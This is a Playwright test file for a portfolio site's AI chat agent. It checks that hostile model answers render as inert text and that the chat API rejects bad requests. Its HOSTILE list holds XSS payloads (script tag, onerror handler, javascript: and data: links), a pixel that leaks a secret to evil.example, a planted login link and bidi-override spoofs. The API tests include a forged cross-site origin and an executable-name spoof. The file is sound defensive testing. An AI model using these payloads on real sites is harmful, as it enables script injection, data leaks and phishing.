import { expect, test, type Page } from "@playwright/test";
import { mockChat, mockGithub, quietNetwork, useArabic } from "./mocks";

// The agent under attack, with no model: hostile answers through the scripted stream, a long chat, the
// browser-facing limits, and requests a script (not a browser) can send to the API.
test.use({ viewport: { width: 1440, height: 1000 }, reducedMotion: "reduce" });
test.beforeEach(async ({ page }) => { await quietNetwork(page); await mockGithub(page); });

const input = (page: Page) => page.getByRole("textbox", { name: "Chat input" });
async function ask(page: Page, text: string) {
  await input(page).fill(text);
  await page.getByRole("button", { name: "Send message", exact: true }).click();
}

// What a model talked into it (or a poisoned source) could emit. All of it must stay inert text.
const HOSTILE = [
  "<script>window.__pwned = 1</script>",
  '<img src=x onerror="window.__pwned = 1">',
  "[click me](javascript:window.__pwned=1)",
  "[data link](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
  "![tracking pixel](https://evil.example/pixel.png?leak=secret)",
  "[Book an interview](https://taaqib-booking.example/login), or paste https://taaqib-booking.example/login",
  "[Reva AI code](https://github.com/taaqib-masood/smart-hospital-agent)",
  "‮evil text reversed‬ and zero​width",
  "| " + Array.from({ length: 40 }, (_, i) => "c" + i).join(" | ") + " |\n|" + "---|".repeat(40),
  ">".repeat(300) + " deep quote",
  Array.from({ length: 150 }, (_, i) => "  ".repeat(i) + "- level " + i).join("\n"),
  "end of hostile answer",
].join("\n\n");

test("a hostile answer renders as inert text and the page stays usable", async ({ page }) => {
  const errors: string[] = [], external: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("request", (r) => { if (r.url().includes("evil.example")) external.push(r.url()); });
  page.on("dialog", (d) => { errors.push("dialog: " + d.message()); void d.dismiss(); });
  const chat = await mockChat(page);
  chat.scenario = "markdown";
  chat.answer = HOSTILE;
  await page.goto("/");
  await ask(page, "Compare your repos");
  const answer = page.locator("#agent .agent-md").last();
  await expect(answer).toContainText("end of hostile answer", { timeout: 10_000 });
  expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
  expect(await answer.locator("script, iframe, object, embed, img").count(), "no active or loading elements from an answer").toBe(0);
  const hrefs = await answer.locator("a").evaluateAll((as) => as.map((a) => a.getAttribute("href") ?? ""));
  expect(hrefs.filter((h) => /^(javascript|data|vbscript):/i.test(h)), "no script or data links").toEqual([]);
  expect(hrefs.filter((h) => h.includes("taaqib-booking.example")), "a planted link is plain text, not clickable").toEqual([]);
  expect(hrefs, "links the agent was given stay clickable").toContain("https://github.com/taaqib-masood/smart-hospital-agent");
  expect(external, "nothing is fetched from a host the answer names").toEqual([]);
  expect(errors).toEqual([]);
  await expect(input(page)).toBeEditable();
});

test("a 17-question chat keeps working: only recent turns are sent", async ({ page }) => {
  const chat = await mockChat(page);
  await page.goto("/");
  for (let i = 1; i <= 17; i++) {
    await ask(page, `Question ${i}`);
    await expect(page.locator("#agent").getByText("Mock portfolio answer.")).toHaveCount(i);
  }
  const sizes = chat.requests.map((r) => r.body.messages.length);
  expect(Math.max(...sizes), "the server keeps the last 8 messages and rejects more than 30").toBeLessThanOrEqual(8);
  expect(chat.requests.at(-1)!.body.messages.at(-1)!.parts[0].text).toBe("Question 17");
});

test("the input stops at the server's 2,000-character limit", async ({ page }) => {
  await mockChat(page);
  await page.goto("/");
  await expect(input(page)).toHaveAttribute("maxlength", "2000");
});

test("limit and provider errors read clearly, in Arabic too", async ({ page, context }) => {
  const chat = await mockChat(page);
  chat.scenario = "error";
  chat.status = 429;
  chat.error = "The AI agent has reached its limit for now.";
  await page.goto("/");
  await ask(page, "Hello");
  await expect(page.locator("#agent [role=alert]")).toContainText("reached its limit");

  await useArabic(context);
  chat.scenario = "stream-error";
  chat.error = "The agent is rate limited by the model provider. Try again in a minute.";
  await page.goto("/");
  await ask(page, "مرحبا");
  const alert = page.locator("#agent [role=alert]");
  await expect(alert).toBeVisible();
  expect(await alert.textContent(), "a streamed error is shown in Arabic").not.toContain("rate limited by the model provider");
});

// Requests a script can send. The test server has no model key, so anything that passes every guard is a 503.
test.describe("API guards", () => {
  const url = "/api/chat/stream";
  const valid = { messages: [{ role: "user", parts: [{ type: "text", text: "Hi" }] }] };
  const json = { "content-type": "application/json" };

  test("cross-site writes are refused, prefetch headers or not", async ({ request }) => {
    for (const extra of [{}, { purpose: "prefetch" }, { "next-router-prefetch": "1" }, { "sec-purpose": "prefetch" }] as Record<string, string>[]) {
      const res = await request.post(url, { headers: { ...json, origin: "https://evil.example", ...extra }, data: valid });
      expect(res.status(), "cross-site with " + JSON.stringify(extra)).toBe(403);
    }
    const sneaky = await request.post(url, { headers: { ...json, "sec-fetch-site": "cross-site" }, data: valid });
    expect(sneaky.status()).toBe(403);
  });

  test("only JSON, only POST, only sane sizes and shapes", async ({ request }) => {
    expect((await request.post(url, { headers: { "content-type": "text/plain" }, data: JSON.stringify(valid) })).status()).toBe(415);
    expect((await request.get(url)).status()).toBe(405);
    expect((await request.post(url, { headers: json, data: "{not json" })).status()).toBe(400);
    expect((await request.post(url, { headers: json, data: { messages: [] } })).status()).toBe(400);
    const many = { messages: Array.from({ length: 31 }, (_, i) => ({ role: i % 2 ? "assistant" : "user", parts: [{ type: "text", text: "x" }] })) };
    expect((await request.post(url, { headers: json, data: many })).status()).toBe(400);
    const huge = { messages: [{ role: "user", parts: [{ type: "text", text: "x".repeat(200_000) }] }] };
    expect((await request.post(url, { headers: json, data: huge })).status(), "a 200 kB body is refused before parsing").toBe(413);
    const question = { messages: [{ role: "user", parts: [{ type: "text", text: "Tell me about your testing approach" }] }] };
    const res = await request.post(url, { headers: json, data: question });
    expect(res.status(), "a question for the model reaches the model step (offline here)").toBe(503);
    expect(await res.text()).not.toMatch(/GROQ|OPENROUTER|API_KEY/);
    // The router answers rule questions in code, so they work with no model key at all.
    const rule = await request.post(url, { headers: json, data: valid });
    expect(rule.status(), "a greeting is answered by the router, offline or not").toBe(200);
  });

  test("contact names can't carry bidi overrides; the digest cron needs its secret", async ({ request }) => {
    const spoof = await request.post("/api/contact", { headers: json, data: { name: "Bob\u202Egnp.exe", email: "a@b.co", message: "Hello there" } });
    expect(spoof.status(), "a right-to-left override in the name is refused").toBe(400);
    for (const authorization of [undefined, "Bearer wrong", "Bearer "]) {
      const res = await request.get("/api/cron/questions", { headers: authorization ? { authorization } : {} });
      expect(res.status(), "cron with " + String(authorization)).toBe(401);
    }
  });
});
